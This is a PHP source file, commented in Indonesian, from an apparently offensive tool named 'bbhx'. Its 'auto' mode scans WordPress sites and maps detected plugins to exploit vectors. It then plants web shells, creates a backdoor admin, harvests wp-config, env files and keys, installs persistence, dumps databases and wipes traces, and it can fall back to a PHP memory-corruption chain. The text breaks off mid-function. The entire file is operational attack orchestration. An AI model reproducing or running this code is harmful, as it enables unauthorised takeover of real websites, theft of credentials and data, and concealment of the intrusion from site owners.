<?php
/**
 * bbhx — auto
 * orkestrasi FULL AUTO: scan -> plan -> inject (shell / admin / reset / info) -> info -> cmd.
 *
 * Action `auto` (alias `exploit`) ngejalanin semua tahap tanpa perlu milih modul manual:
 *   1) scan        recon lengkap (cmd_scan: WP, plugin+versi, theme, user, uploads, checks, vuln hits)
 *   2) plan        vektor dari vuln_db + plugin terdeteksi, diurut, difilter --only / --skip
 *   3) inject      acquire_shell(): semua modul unauth + core wp2shell + admin baru/reset + login + upload/editor
 *                  plus auto-inject non-shell (ics-calendar args injection) kalau plugin terdeteksi
 *   4) info        shell_quick_info() (PHP/user/WP/SAPI/shell v)
 *   5) cmd         `whoami` (atau --auto-cmd "CMD") lewat shell yang didapat
 *   6) laporan     ringkasan tahap (ok / fail / skip), shell URL + panel URL, JSON record `auto`
 *
 * Default AMAN (non-destruktif): berhenti di shell pertama, cuma info + 1 command.
 * Opt-in:
 *   --auto-full      mode galak: kumpulkan kandidat shell (maks 6) -> pilih terbaik (v4) -> upgrade ke v4 bila perlu
 *                    -> harvest -> wpadmin (admin cadangan) -> persist (default mu; --op buat mode lain)
 *                    -> dump (cuma kalau --out/--tables) -> cmd. Semua tahap masuk `stages` + JSON.
 *   --auto-cleanup   bersihin jejak di akhir (persist/user/komentar bbhx*, --paths) = cleanup --force
 *   --auto-wipe      cleanup + hapus shell sendiri + best-effort hapus kandidat shell lain (wipe --force)
 *   --no-fallback    matiin fallback cross-lane (wp gagal total -> php2shell; php2shell gagal -> wp auto)
 *   --shell-url URL  pakai shell yang sudah ada (verify dulu) tanpa acquire.
 *
 * --dry-run berhenti setelah plan (scan + plan doang, tanpa request inject).
 * --only a,b / --skip a,b filter vektor (slug plugin, `wp2shell`/`core`, `ics-calendar`).
 */

/** vektor per slug: jenis dampak + metode singkat */
function auto_vector_map() {
    return [
        'wp-file-manager'      => ['kind' => 'shell', 'method' => 'elFinder unauth upload -> shell'],
        'simple-file-list'     => ['kind' => 'shell', 'method' => 'upload .png -> rename .php -> shell'],
        'revslider'            => ['kind' => 'shell', 'method' => 'update_plugin zip upload -> shell'],
        'wp-symposium'         => ['kind' => 'shell', 'method' => 'UploadHandler unauth upload -> shell'],
        'pro-elements'         => ['kind' => 'shell', 'method' => 'Elementor Form upload timing -> shell'],
        'elementor-pro'        => ['kind' => 'shell', 'method' => 'Elementor Form upload timing -> shell'],
        'forminator'           => ['kind' => 'shell', 'method' => 'forged Select upload -> shell'],
        'ninja-forms-uploads'  => ['kind' => 'shell', 'method' => 'temp-name traversal upload -> shell'],
        'activitypub'          => ['kind' => 'shell', 'method' => 'emoji cache upload -> shell (butuh payload server)'],
        'gravityforms'         => ['kind' => 'shell', 'method' => 'upload_tmp_file (hidden+empty ext) / form upload polyglot / copy_post_image .php'],
        'wp-rocket'            => ['kind' => 'shell', 'method' => 'beacon font Host Fonts Locally -> shell (butuh payload TLS server)'],
        'locateandfilter'      => ['kind' => 'shell', 'method' => 'cache-preview.json include -> shell (Linux)'],
        'flozen-theme'         => ['kind' => 'shell', 'method' => 'font upload zip (wp_handle_upload + zip_packet_font) -> unzip uploads/nasa-custom-fonts -> shell'],
        'zella-theme'          => ['kind' => 'shell', 'method' => 'font upload zip (wp_handle_upload + zip_packet_font) -> unzip uploads/nasa-custom-fonts -> shell'],
        'wp2shell'             => ['kind' => 'admin', 'method' => 'REST batch desync + SQLi -> admin baru'],
        'acf-extended'         => ['kind' => 'admin', 'method' => 'form[render] callable -> admin baru'],
        'the-events-calendar'  => ['kind' => 'reset', 'method' => 'komentar event gadget -> reset password admin'],
        'ics-calendar'         => ['kind' => 'info',  'method' => 'AJAX args injection (feed/SSRF/opsi; bukan shell)'],
        'elementor'            => ['kind' => 'info',  'method' => 'Contributor+ stored XSS (butuh login)'],
        'header-footer-elementor' => ['kind' => 'info', 'method' => 'unauth shortcode exec via search query (probe read-only; belum jalur shell)'],
        'hostinger-reach'      => ['kind' => 'info',  'method' => 'unauth contact list/tag manipulation via REST (butuh akun Reach)'],
        'litespeed-cache'      => ['kind' => 'info',  'method' => 'cache exposure / Admin+ multisite settings (bukan shell)'],
        'modern-cart'          => ['kind' => 'info',  'method' => 'Shop Manager+ stored XSS / input validation (bukan shell)'],
        'woocommerce'          => ['kind' => 'info',  'method' => 'Shop Manager+/Editor+ XSS, priv esc, cache exposure (butuh login)'],
        'woocommerce-payments' => ['kind' => 'info',  'method' => 'stored XSS via order note intent_id (butuh akses)'],
        'wp-live-chat-support' => ['kind' => 'info',  'method' => 'stored XSS autoconfigure callus_url (butuh nonce) / check_update'],
        'core'                 => ['kind' => 'info',  'method' => 'core CVE (SQLi/injection; butuh kredensial)'],
    ];
}

/** "a, b ,c" -> ['a','b','c'] (lowercase, unik) */
function auto_list_opt($v) {
    $out = [];
    foreach (explode(',', strtolower((string) $v)) as $x) {
        $x = trim($x);
        if ($x !== '' && !in_array($x, $out, true)) $out[] = $x;
    }
    return $out;
}

/** slug diizinkan? hormati --only / --skip (alias: wp2shell<->core, wp-file-manager<->elfinder) */
function auto_slug_allowed($slug, array $opts) {
    $slug = strtolower((string) $slug);
    $alias = ['wp2shell' => ['wp2shell', 'core'], 'wp-file-manager' => ['wp-file-manager', 'elfinder']];
    $names = $alias[$slug] ?? [$slug];
    $only = auto_list_opt($opts['only'] ?? '');
    $skip = auto_list_opt($opts['skip'] ?? '');
    if ($only) {
        $hit = false;
        foreach ($names as $n) if (in_array($n, $only, true)) { $hit = true; break; }
        if (!$hit) return false;
    }
    foreach ($names as $n) if (in_array($n, $skip, true)) return false;
    return true;
}

/** slug vektor dari target hit (mis. "locateandfilter 1.7" -> locateandfilter, "core 7.0.1" -> wp2shell kalau rentang) */
function auto_hit_slug(array $hit, $wpVersion) {
    $t = (string) ($hit['target'] ?? '');
    if (stripos($t, 'core') === 0) {
        return (function_exists('w2s_version_affected') && w2s_version_affected($wpVersion)) ? 'wp2shell' : 'core';
    }
    if (preg_match('/^([A-Za-z0-9_.-]+)/', $t, $m)) return strtolower($m[1]);
    return strtolower($t);
}

/**
 * Susun rencana vektor dari vuln hits.
 * @return array daftar entri: slug, target, version, cve, kind, method, enabled, skip_reason, note
 */
function auto_plan(array $recon, array $hits, array $opts) {
    $map = auto_vector_map();
    $plugins = $recon['plugins'] ?? [];
    $plan = [];
    $seen = [];
    foreach ($hits as $v) {
        $slug = auto_hit_slug($v, $recon['wp']['version'] ?? null);
        if (isset($seen[$slug])) continue;
        $seen[$slug] = true;
        $vec = $map[$slug] ?? ['kind' => 'info', 'method' => 'CVE di DB bawaan (belum ada modul otomatis)'];
        $enabled = auto_slug_allowed($slug, $opts);
        $skipReason = '';
        if (!$enabled) {
            $only = auto_list_opt($opts['only'] ?? '');
            $skip = auto_list_opt($opts['skip'] ?? '');
            $skipReason = $only ? 'tidak ada di --only' : 'di --skip';
        }
        $ver = $plugins[$slug]['version'] ?? ($recon['themes'][$slug]['version'] ?? null);
        if ($slug === 'wp2shell' || $slug === 'core') $ver = $recon['wp']['version'] ?? null;
        $plan[] = [
            'slug' => $slug,
            'target' => (string) ($v['target'] ?? $slug),
            'version' => $ver,
            'cve' => (string) ($v['cve'] ?? ''),
            'kind' => $vec['kind'],
            'method' => $vec['method'],
            'enabled' => $enabled,
            'skip_reason' => $skipReason,
            'note' => !empty($v['unknown_version']) ? 'versi tidak diketahui -> tetap dicoba, bisa false positive' : '',
        ];
    }
    // plugin/tema dengan vektor dikenal tapi tidak ada di vuln hits (mis. DB gak punya entri)
    foreach ($map as $slug => $vec) {
        if (isset($seen[$slug]) || $slug === 'core' || $slug === 'wp2shell') continue;
        $inPlugins = isset($plugins[$slug]);
        $inThemes  = isset($recon['themes'][$slug]);
        if (!$inPlugins && !$inThemes) continue;
        // tema: kalau versi diketahui & gak masuk hits (mis. sudah ditambal) -> jangan dimasukin plan
        if ($inThemes && !$inPlugins) {
            $tver = $recon['themes'][$slug]['version'] ?? null;
            if ($tver !== null) continue;
            $ver = null;
        } else {
            $ver = $plugins[$slug]['version'] ?? null;
        }
        // ics-calendar punya cek versi sendiri (fixed 12.4.0) walau DB max sama
        $seen[$slug] = true;
        $enabled = auto_slug_allowed($slug, $opts);
        $plan[] = [
            'slug' => $slug,
            'target' => $slug . ($ver ? ' ' . $ver : ''),
            'version' => $ver,
            'cve' => '',
            'kind' => $vec['kind'],
            'method' => $vec['method'],
            'enabled' => $enabled,
            'skip_reason' => $enabled ? '' : ((auto_list_opt($opts['only'] ?? '')) ? 'tidak ada di --only' : 'di --skip'),
            'note' => 'tidak ada di vuln_db (vektor tetap dicoba kalau modul punya cek versi sendiri)',
        ];
    }
    return $plan;
}

/** ada vektor shell/admin/reset yang aktif? kalau gak ada (mis. --only ics-calendar), acquire_shell dilewati. */
function auto_has_shell_vector(array $plan, array $opts) {
    foreach ($plan as $p) {
        if (!empty($p['enabled']) && in_array($p['kind'], ['shell', 'admin', 'reset'], true)) return true;
    }
    // kredensial manual (-U/-P) tetap dianggap vektor login
    if (!empty($opts['users']) && !empty($opts['pass'])) return true;
    return false;
}

/** auto-inject khusus ICS Calendar (non-shell): args injection via data-args key. null kalau plugin tidak terdeteksi & tidak dipaksa --only. */
function auto_ics_stage(Http $h, array $opts, array $recon) {
    $forced = in_array('ics-calendar', auto_list_opt($opts['only'] ?? ''), true);
    if (!isset($recon['plugins']['ics-calendar']) && !$forced) return null;
    head('AUTO ICS INJECT');
    if (!auto_slug_allowed('ics-calendar', $opts)) {
        dim('ics-calendar di-skip (--only/--skip)');
        return ['status' => 'skip', 'detail' => 'di-skip --only/--skip', 'version' => null];
    }
    $ver = ics_version($h);
    if ($ver !== null && !ics_ver_vuln($ver)) {
        warn('ics-calendar ' . $ver . ' sudah ditambal (butuh <= 12.3.2; fixed 12.4.0)');
        return ['status' => 'skip', 'detail' => 'ics-calendar ' . $ver . ' patched', 'version' => $ver];
    }
    $keys = [];
    if (!empty($opts['args_key'])) {
        $k = strtolower(trim((string) $opts['args_key']));
        if (ics_valid_key($k)) $keys = [$k];
    } else {
        $page = !empty($opts['page']) ? (string) $opts['page'] : '/';
        $pr = $h->request($h->u($page));
        $keys = ics_extract_keys($pr['body']);
        dim('halaman ' . $page . ' (code ' . $pr['code'] . '): ' . count($keys) . ' data-args key');
    }
    if (!$keys) {
        warn('data-args key ICS tidak ketemu (pakai --page PATH halaman berisi kalender, atau --args-key HEX)');
        return ['status' => 'fail', 'detail' => 'data-args key tidak ketemu', 'version' => $ver];
    }
    $marker = ics_marker();
    $inject = [
        'title' => $marker,
        'view' => (!empty($opts['view'])) ? (string) $opts['view'] : 'month',
    ];
    if (!empty($opts['ics_url'])) $inject['url'] = (string) $opts['ics_url'];
    foreach ($keys as $key) {
        $d = '';
        if (ics_inject_check($h, $key, $inject, $marker, $d)) {
            ok('args injection OK (key ' . $key . '): ' . $d);
            return ['status' => 'ok', 'detail' => 'key ' . $key . ' title=' . $marker, 'version' => $ver, 'key' => $key, 'marker' => $marker];
        }
        dim('key ' . $key . ' tidak kena (' . $d . ')');
    }
    warn('args injection gagal di semua key');
    return ['status' => 'fail', 'detail' => 'args injection gagal', 'version' => $ver];
}

/** hasil auto dianggap sukses? (shell dapat ATAU ics injection OK ATAU dry-run) */
function auto_res_ok(array $res) {
    if (!empty($res['dry_run'])) return true;
    if (!empty($res['shell'])) return true;
    if (isset($res['ics']['status']) && $res['ics']['status'] === 'ok') return true;
    return false;
}

/** peringkat kandidat shell: versi lebih tinggi menang, exec_engine jadi nilai tambah. */
function auto_shell_rank($si) {
    if (!is_array($si)) return 1;
    return max(1, (int) ($si['shell_version'] ?? 2)) * 10 + (!empty($si['exec_engine']) ? 2 : 0);
}

/** pilih kandidat shell terbaik dari daftar (info di-query sekali per kandidat). Return [shell, info, daftar_info]. */
function auto_pick_shell(Http $h, array $cands) {
    $best = null; $bestSi = null; $bestRank = -1; $list = [];
    foreach ($cands as $c) {
        if (!is_array($c)) continue;
        $u = (string) ($c['url'] ?? '');
        if ($u === '') continue;
        $si = shell_quick_info($h, $u);
        $list[] = [
            'url' => $u,
            'type' => (string) ($c['type'] ?? ''),
            'shell_version' => $si ? (int) ($si['shell_version'] ?? 2) : 1,
            'exec_engine' => $si ? (string) ($si['exec_engine'] ?? '') : '',
        ];
        $rank = auto_shell_rank($si);
        if ($rank > $bestRank) { $bestRank = $rank; $best = $c; $bestSi = $si; }
    }
    if ($best === null && $cands) {
        $best = reset($cands);
        $bestSi = is_array($best) ? shell_quick_info($h, (string) ($best['url'] ?? '')) : null;
    }
    return [$best, $bestSi, $list];
}

/**
 * FULL AUTO lane WP (tidak exit, tidak print laporan akhir):
 * scan -> plan -> inject/collect -> [full: upgrade -> harvest -> wpadmin -> persist -> dump] -> info -> cmd -> [cleanup/wipe].
 * Return ['ok','dry_run','shell','shells','shells_info','ics','plan','stages','recon'].
 */
function auto_run(Http $h, array $opts) {
    global $G;
    $stages = [];
    $shell = null;
    $shells = [];
    $shellsInfo = [];
    $ics = null;

    head('AUTO: SCAN -> INJECT');
    $recon = cmd_scan($h, $opts);
    record('target', $h->base);
    $hits = vuln_hits($recon['plugins'] ?? [], $recon['wp']['version'] ?? null, $recon['themes'] ?? []);
    $stages[] = ['stage' => 'scan', 'status' => 'ok', 'detail' => count($recon['plugins'] ?? []) . ' plugin, ' . count($recon['themes'] ?? []) . ' tema, ' . count($hits) . ' hit DB'];
    if (!empty($recon['wp']['version'])) record('wp_version', $recon['wp']['version']);

    $plan = auto_plan($recon, $hits, $opts);
    record('auto_plan', $plan);
    head('AUTO PLAN (' . count($plan) . ' vektor)');
    if (!$plan) warn('tidak ada vektor dari DB bawaan / plugin dikenal' . ((!empty($opts['users']) && !empty($opts['pass'])) ? ' -> lanjut jalur kredensial -U/-P' : ''));
    foreach ($plan as $i => $p) {
        $line = sprintf('%d. %s%s — %s [%s]', $i + 1, $p['slug'], $p['version'] ? ' ' . $p['version'] : '', $p['method'], $p['kind']);
        if ($p['enabled']) info($line);
        else dim($line . ' (skip: ' . $p['skip_reason'] . ')');
        if (!empty($p['note']) && $p['enabled']) dim('   catatan: ' . $p['note']);
    }

    if (!empty($opts['dry_run'])) {
        ok('dry-run: scan + plan selesai, inject dilewati');
        return ['ok' => true, 'dry_run' => true, 'shell' => null, 'shells' => [], 'shells_info' => [], 'ics' => null,
            'plan' => $plan, 'stages' => $stages, 'recon' => $recon];
    }

    $runShell = auto_has_shell_vector($plan, $opts);
    $full = !empty($opts['auto_full']);
    $manual = (isset($opts['shell_url']) && $opts['shell_url'] !== null && $opts['shell_url'] !== '') ? (string) $opts['shell_url'] : '';

    $manualOk = false;
    if ($manual !== '') {
        $manualOk = verify_shell($h, $manual);
        if (!$manualOk) warn('--shell-url tidak terverifikasi (mati / bukan bbhx shell): ' . $manual);
    }
    if ($manualOk) {
        $mk = (isset($opts['key']) && $opts['key'] !== null && $opts['key'] !== '') ? (string) $opts['key'] : shell_state_key($h, $manual);
        $seeded = ['url' => $manual, 'type' => 'manual --shell-url', 'user' => null];
        if ($mk !== '') $seeded['key'] = $mk;
        $shells = [$seeded];
        $shell = $seeded;
        ok('pakai shell dari --shell-url: ' . $manual);
        $stages[] = ['stage' => 'inject', 'status' => 'ok', 'detail' => $manual . ' [manual --shell-url]'];
    } elseif ($runShell) {
        head('AUTO INJECT');
        if ($full) {
            // mode galak: kumpulkan semua kandidat shell (maks 6 di acquire_shell) lalu pilih terbaik
            $cand = [];
            acquire_shell($h, $opts, $recon, $cand);
            $shells = is_array($cand) ? array_values($cand) : [];
            if (count($shells) > 1) {
                list($shell, $si0, $shellsInfo) = auto_pick_shell($h, $shells);
                $stages[] = ['stage' => 'inject', 'status' => 'ok', 'detail' => count($shells) . ' kandidat: ' . implode(', ', array_map(function ($c) { return (string) ($c['url'] ?? '?'); }, $shells))];
                ok('pilih terbaik dari ' . count($shells) . ' kandidat: ' . $shell['url']);
            } elseif ($shells) {
                $shell = $shells[0];
                $stages[] = ['stage' => 'inject', 'status' => 'ok', 'detail' => $shell['url'] . ' [' . $shell['type'] . ']'];
            }
        } else {
            $one = acquire_shell($h, $opts, $recon);
            if ($one) { $shells = [$one]; $shell = $one; }
        }
        if ($shells) {
            if ($shell === null) $shell = $shells[0];
            save_state($h->base, ['shell' => $shell]);
        } else {
            $stages[] = ['stage' => 'inject', 'status' => 'fail', 'detail' => 'tidak ada jalur shell/akun yang berhasil'];
        }
    } else {
        warn('tidak ada vektor shell/admin yang aktif -> tahap inject shell dilewati');
        $stages[] = ['stage' => 'inject', 'status' => 'skip', 'detail' => 'tidak ada vektor shell/admin (--only/--skip)'];
    }

    // non-shell injection: ICS Calendar args injection (kalau plugin terdeteksi / dipaksa --only)
    $ics = auto_ics_stage($h, $opts, $recon);
    if ($ics !== null) {
        $stages[] = ['stage' => 'ics_inject', 'status' => $ics['status'], 'detail' => $ics['detail']];
        record('ics_inject', $ics);
    }

    $si = null;
    if ($shell) {
        $surl = (string) $shell['url'];
        head('SHELL OK');
        $si = shell_quick_info($h, $surl);
        bbhx_box('ACCESS GRANTED', [
            'target' => $h->base,
            'shell'  => $surl,
            'method' => $shell['type'],
            'info'   => $si ? shell_info_line($si) : 'n/a',
        ], 'g');
        ok($surl . '  [' . $shell['type'] . ']');
        record('shell', $shell);
        if ($si) {
            record('shell_info', $si);
            $stages[] = ['stage' => 'info', 'status' => 'ok', 'detail' => shell_info_line($si)];
        } else {
            $stages[] = ['stage' => 'info', 'status' => 'skip', 'detail' => 'shell tidak merespons ?bbhx=info (shell v1?)'];
        }
        if (!$shellsInfo && $shells) {
            $shellsInfo = [];
            foreach ($shells as $c) {
                if (!is_array($c)) continue;
                $ci = $c === $shell ? $si : null;
                $shellsInfo[] = ['url' => (string) ($c['url'] ?? ''), 'type' => (string) ($c['type'] ?? ''),
                    'shell_version' => $ci ? (int) ($ci['shell_version'] ?? 2) : null, 'exec_engine' => $ci ? (string) ($ci['exec_engine'] ?? '') : ''];
            }
        }

        $sopts = $opts;
        $sopts['shell_url'] = $surl;
        $sopts['key'] = (isset($shell['key']) && $shell['key'] !== '') ? (string) $shell['key'] : ($opts['key'] ?? null);
        $sopts['_soft'] = true;

        // ---- mode galak (opt-in): upgrade -> harvest -> wpadmin -> persist -> dump
        if ($full) {
            $ver = $si ? (int) ($si['shell_version'] ?? 2) : 1;
            $v4 = ($ver >= 4);
            if ($v4) {
                $stages[] = ['stage' => 'upgrade', 'status' => 'skip', 'detail' => 'shell sudah v' . $ver];
            } else {
                $oldUrl = $surl;
                $upOk = cmd_upgrade($h, $sopts);
                $upRec = $G['data']['upgrade'] ?? null;
                if ($upOk) {
                    $newUrl = (is_array($upRec) && !empty($upRec['url'])) ? (string) $upRec['url'] : $oldUrl;
                    $st = load_state($h->base);
                    if (!empty($st['shell']) && is_array($st['shell']) && ($st['shell']['url'] ?? '') === $newUrl) {
                        $shell = $st['shell'];
                    } else {
                        $shell['url'] = $newUrl;
                        $shell['sv'] = 4;
                    }
                    $surl = (string) $shell['url'];
                    $si2 = shell_quick_info($h, $surl);
                    if ($si2) $si = $si2;
                    if ($si) { $v4 = ((int) ($si['shell_version'] ?? 0) >= 4); }
                    $sopts['shell_url'] = $surl;
                    if (!empty($shell['key'])) $sopts['key'] = (string) $shell['key'];
                    $stages[] = ['stage' => 'upgrade', 'status' => 'ok', 'detail' => 'v' . $ver . ' -> v4 ' . ($newUrl !== $oldUrl ? 'file baru ' . $newUrl : 'in-place')];
                    record('shell', $shell);
                    if ($si) record('shell_info', $si);
                } else {
                    $stages[] = ['stage' => 'upgrade', 'status' => 'fail', 'detail' => 'upgrade v' . $ver . ' -> v4 gagal; langkah butuh-v4 dilewati'];
                }
            }
            if (!$v4) {
                foreach (['harvest', 'wpadmin', 'persist'] as $nm) $stages[] = ['stage' => $nm, 'status' => 'skip', 'detail' => 'butuh shell v4'];
            } else {
                $okH = cmd_harvest($h, $sopts);
                $hj = $G['data']['harvest'] ?? null;
                $stages[] = ['stage' => 'harvest', 'status' => $okH ? 'ok' : 'fail', 'detail' => $okH
                    ? (count((array) ($hj['env'] ?? [])) . ' env, ' . count((array) ($hj['keys'] ?? [])) . ' key, ' . count((array) ($hj['backups'] ?? [])) . ' backup, wp-config ' . (!empty($hj['wp_config']['found']) ? 'ketemu' : 'tidak ketemu'))
                    : 'harvest gagal'];

                $okA = cmd_wpadmin($h, $sopts);
                $aj = $G['data']['wpadmin'] ?? null;
                $stages[] = ['stage' => 'wpadmin', 'status' => $okA ? 'ok' : 'fail', 'detail' => ($okA && is_array($aj))
                    ? ('admin ' . ($aj['user_login'] ?? '?') . ' role=' . implode(',', (array) ($aj['roles'] ?? [])))
                    : 'gagal bikin admin cadangan'];

                if ($sopts['op'] === null || $sopts['op'] === '') $sopts['op'] = 'mu';
                $okP = cmd_persist($h, $sopts);
                $pj = $G['data']['persist'] ?? null;
                $okModes = [];
                foreach ((array) ($pj['installed'] ?? []) as $it) if (!empty($it['ok'])) $okModes[] = (string) ($it['mode'] ?? '?');
                $stages[] = ['stage' => 'persist', 'status' => $okP ? 'ok' : 'fail', 'detail' => $okP
                    ? ('mode ' . $sopts['op'] . ' -> ' . ($pj['path'] ?? '?') . ($okModes ? ' [' . implode(',', $okModes) . ']' : ''))
                    : 'persist gagal'];

                if (($opts['out'] !== null && $opts['out'] !== '') || ($opts['tables'] !== null && $opts['tables'] !== '')) {
                    $okD = cmd_dump($h, $sopts);
                    $dj = $G['data']['dump'] ?? null;
                    $stages[] = ['stage' => 'dump', 'status' => $okD ? 'ok' : 'fail', 'detail' => ($okD && is_array($dj))
                        ? ((string) ($dj['local'] ?? '?') . ' (' . (int) ($dj['bytes'] ?? 0) . ' b)') : 'dump gagal'];
                } else {
                    $stages[] = ['stage' => 'dump', 'status' => 'skip', 'detail' => 'butuh --out atau --tables buat dump'];
                }
            }
        }

        // ---- cmd
        $cmd = ($opts['auto_cmd'] !== null && $opts['auto_cmd'] !== '') ? (string) $opts['auto_cmd'] : 'whoami';
        head('AUTO CMD: ' . $cmd);
        $r = $h->request(shell_url_action($surl, $cmd));
        $out = rtrim((string) $r['body']);
        if (!$G['json']) fwrite(STDOUT, $out . PHP_EOL);
        record('auto_cmd', ['cmd' => $cmd, 'code' => $r['code'], 'output' => (string) $r['body']]);
        $stages[] = ['stage' => 'cmd', 'status' => ($r['code'] === 200 && $out !== '') ? 'ok' : ($r['code'] === 200 ? 'skip' : 'fail'),
            'detail' => $cmd . ' -> code ' . $r['code'] . ($out !== '' ? ' output=' . substr(preg_replace('/\s+/', ' ', $out), 0, 120) : ' output kosong')];

        dim('pakai: ' . $surl . '?bbhx=<command>');
        $pkey = (string) ($shell['key'] ?? shell_state_key($h, $surl));
        dim('panel: ' . shell_url_action($surl, 'panel', ['k' => $pkey]));
        if ($si && (int) ($si['shell_version'] ?? 2) < 4) dim('upgrade ke shell v4: php bbhx.php -u ' . $h->base . ' upgrade');

        // ---- cleanup / wipe (opt-in, jalan paling akhir biar laporan tetap lengkap)
        $wipeReq = !empty($opts['auto_wipe']);
        if (!empty($opts['auto_cleanup']) || $wipeReq) {
            $cso = $sopts;
            $cso['force'] = true;
            $cso['_soft'] = true;
            if ($wipeReq) {
                $okW = cmd_cleanup_wipe($h, $cso, true);
                $wj = $G['data']['wipe'] ?? null;
                $stages[] = ['stage' => 'wipe', 'status' => $okW ? 'ok' : 'fail', 'detail' => $okW
                    ? ('hapus jejak + shell self_deleted=' . (!empty($wj['self_deleted']) ? 'ya' : 'tidak') . ' @ ' . ($wj['self'] ?? $surl))
                    : 'wipe gagal'];
                // kandidat shell lain (kalau mode full ngumpulin >1): best-effort wipe masing-masing file
                $others = [];
                foreach ($shells as $c) {
                    $cu = is_array($c) ? (string) ($c['url'] ?? '') : '';
                    if ($cu !== '' && $cu !== $surl) $others[$cu] = true;
                }
                if ($others) {
                    $doneO = 0; $failO = [];
                    foreach (array_keys($others) as $cu) {
                        $rw = $h->request(shell_url_action($cu, 'wipe', ['confirm' => '1']));
                        $jw = json_decode($rw['body'], true);
                        if (is_array($jw) && !empty($jw['ok']) && !empty($jw['self_deleted'])) $doneO++;
                        else $failO[] = $cu;
                    }
                    $stages[] = ['stage' => 'wipe_others', 'status' => empty($failO) ? 'ok' : 'fail',
                        'detail' => $doneO . '/' . count($others) . ' kandidat shell lain dihapus' . ($failO ? '; gagal: ' . implode(', ', $failO) : '')];
                }
            } else {
                $okC = cmd_cleanup_wipe($h, $cso, false);
                $cj = $G['data']['cleanup'] ?? null;
                $stages[] = ['stage' => 'cleanup', 'status' => $okC ? 'ok' : 'fail', 'detail' => $okC
                    ? (count((array) ($cj['items'] ?? [])) . ' item dibersihkan') : 'cleanup gagal'];
            }
        }
    } else {
        record('shell', null);
    }

    $res = ['ok' => false, 'dry_run' => false, 'shell' => $shell, 'shells' => $shells, 'shells_info' => $shellsInfo,
        'ics' => $ics, 'plan' => $plan, 'stages' => $stages, 'recon' => $recon];
    $res['ok'] = auto_res_ok($res);
    return $res;
}

/**
 * Fallback cross-lane lane wp -> php2shell: kalau stack PHP+Apache cocok profil exact-build
 * DAN ada bukti eksplisit (--probe, atau --cmd + --fetch), coba chain p2s.
 * Tanpa itu: skip (default aman, chain memory-corruption tidak dijalankan otomatis).
 * Return array fallback (bisa skipped=true)|null.
 */
function auto_fallback_p2s(Http $h, array $opts, array $recon, array &$stages) {
    if (!empty($opts['no_fallback'])) return null;
    $fp = $recon['stack'] ?? null;
    if (!is_array($fp)) return null;
    $srv = $fp['server'] ?? [];
    $prod = $srv['product'] ?? null;
    if ($prod !== null && $prod !== 'apache') {
        dbg('fallback php2shell dilewati: web server ' . $prod . ' (bukan Apache)');
        return null;
    }
    $gate = p2s_gate($fp);
    if ($gate['state'] === 'safe' && empty($opts['force'])) {
        dbg('fallback php2shell dilewati: PHP ' . $gate['version'] . ' sudah patched');
        return null;
    }
    list($prof, $why) = p2s_pick_profile($fp, $opts['profile'] ?? null);
    if ($prof === null) {
        dbg('fallback php2shell dilewati: ' . $why);
        return null;
    }
    $hasCmd = $opts['cmd'] !== null && $opts['cmd'] !== '';
    $hasFetch = $opts['fetch'] !== null && $opts['fetch'] !== '';
    $wantProbe = !empty($opts['probe']);
    if (!$wantProbe && !($hasCmd && $hasFetch)) {
        dim('AUTO FALLBACK php2shell dilewati: stack PHP ' . ($fp['php_version'] ?? '?') . ' / Apache cocok profil ' . $prof['name']
            . ', tapi butuh --probe atau --cmd + --fetch (mode aman: chain tidak dijalankan otomatis)');
        $stages[] = ['stage' => 'fallback_php2shell', 'status' => 'skip',
            'detail' => 'profil ' . $prof['name'] . ' cocok; butuh --probe atau --cmd + --fetch'];
        return ['from' => 'wp', 'to' => 'php2shell', 'ok' => false, 'skipped' => true, 'profile' => $prof['name'],
            'reason' => 'butuh --probe atau --cmd + --fetch'];
    }
    head('AUTO FALLBACK: PHP2SHELL');
    info('lane wp gagal total + stack PHP ' . ($fp['php_version'] ?? '?') . ' / Apache cocok profil ' . $prof['name'] . ' -> coba php2shell');
    $po = $opts;
    $po['probe'] = $wantProbe;
    if (!$wantProbe) $po['cmd'] = (string) $opts['cmd'];
    $t = p2s_target($h);
    dim('target raw: ' . $t['scheme'] . '://' . $t['host'] . ':' . $t['port'] . $t['path']);
    if (!$po['probe']) dim('mode --cmd + --fetch: proof via ' . $opts['fetch']);
    $p2res = p2s_run($h, $prof, $po);
    record('php2shell', $p2res);
    print_p2s($p2res, $prof);
    $ok = !empty($p2res['ok']);
    $stages[] = ['stage' => 'fallback_php2shell', 'status' => $ok ? 'ok' : 'fail',
        'detail' => 'php2shell ' . ($p2res['stage'] ?? '?') . ($ok ? ' OK' : ' gagal') . ' [' . $prof['name'] . ($po['probe'] ? ', probe' : ', cmd+fetch') . ']'];
    return ['from' => 'wp', 'to' => 'php2shell', 'ok' => $ok, 'stage' => $p2res['stage'] ?? null, 'profile' => $prof['name'],
        'probe' => !empty($po['probe']), 'error' => $ok ? null : ($p2res['error'] ?? null)];
}

/**
 * Fallback cross-lane lane php2shell -> wp auto (kalau target WordPress + tidak --no-fallback).
 * Return true kalau wp auto sukses (shell/ics), false kalau tidak.
 */
function p2s_fallback_wp(Http $h, array $opts, array $wp, $reason) {
    if (!empty($opts['no_fallback'])) return false;
    if (empty($wp['is_wp'])) { dbg('fallback wp dilewati: target bukan WordPress'); return false; }
    head('FALLBACK: WP AUTO');
    info('php2shell gagal (' . $reason . ') + target WordPress -> coba lane wp auto');
    $t0 = microtime(true);
    $res = auto_run($h, $opts);
    if (!empty($res['dry_run'])) return false;
    $fb = ['from' => 'php2shell', 'to' => 'wp', 'reason' => (string) $reason, 'ok' => auto_res_ok($res)];
    return auto_finalize($h, $res, $opts, $t0, $fb);
}

/** Laporan akhir auto: hitung okAny (hasil utama ATAU fallback ok), print ringkasan, record('auto'). Return okAny. */
function auto_finalize(Http $h, array $res, array $opts, $t0, $fallback = null) {
    $stages = (array) ($res['stages'] ?? []);
    $shell = $res['shell'] ?? null;
    $ics = $res['ics'] ?? null;
    $okAny = auto_res_ok($res) || (is_array($fallback) && !empty($fallback['ok']));
    $secs = round(microtime(true) - $t0, 1);
    head('AUTO SELESAI (' . $secs . ' dtk)');
    foreach ($stages as $s) {
        $line = sprintf('%-16s %-4s %s', $s['stage'], $s['status'], $s['detail']);
        if ($s['status'] === 'ok') ok($line);
        elseif ($s['status'] === 'skip') dim($line);
        else warn($line);
    }
    if (is_array($fallback) && !empty($fallback['to'])) {
        $fskip = !empty($fallback['skipped']);
        $fl = sprintf('%-16s %-4s %s', 'fallback', $fskip ? 'skip' : (!empty($fallback['ok']) ? 'ok' : 'fail'),
            ($fallback['from'] ?? '?') . ' -> ' . $fallback['to']
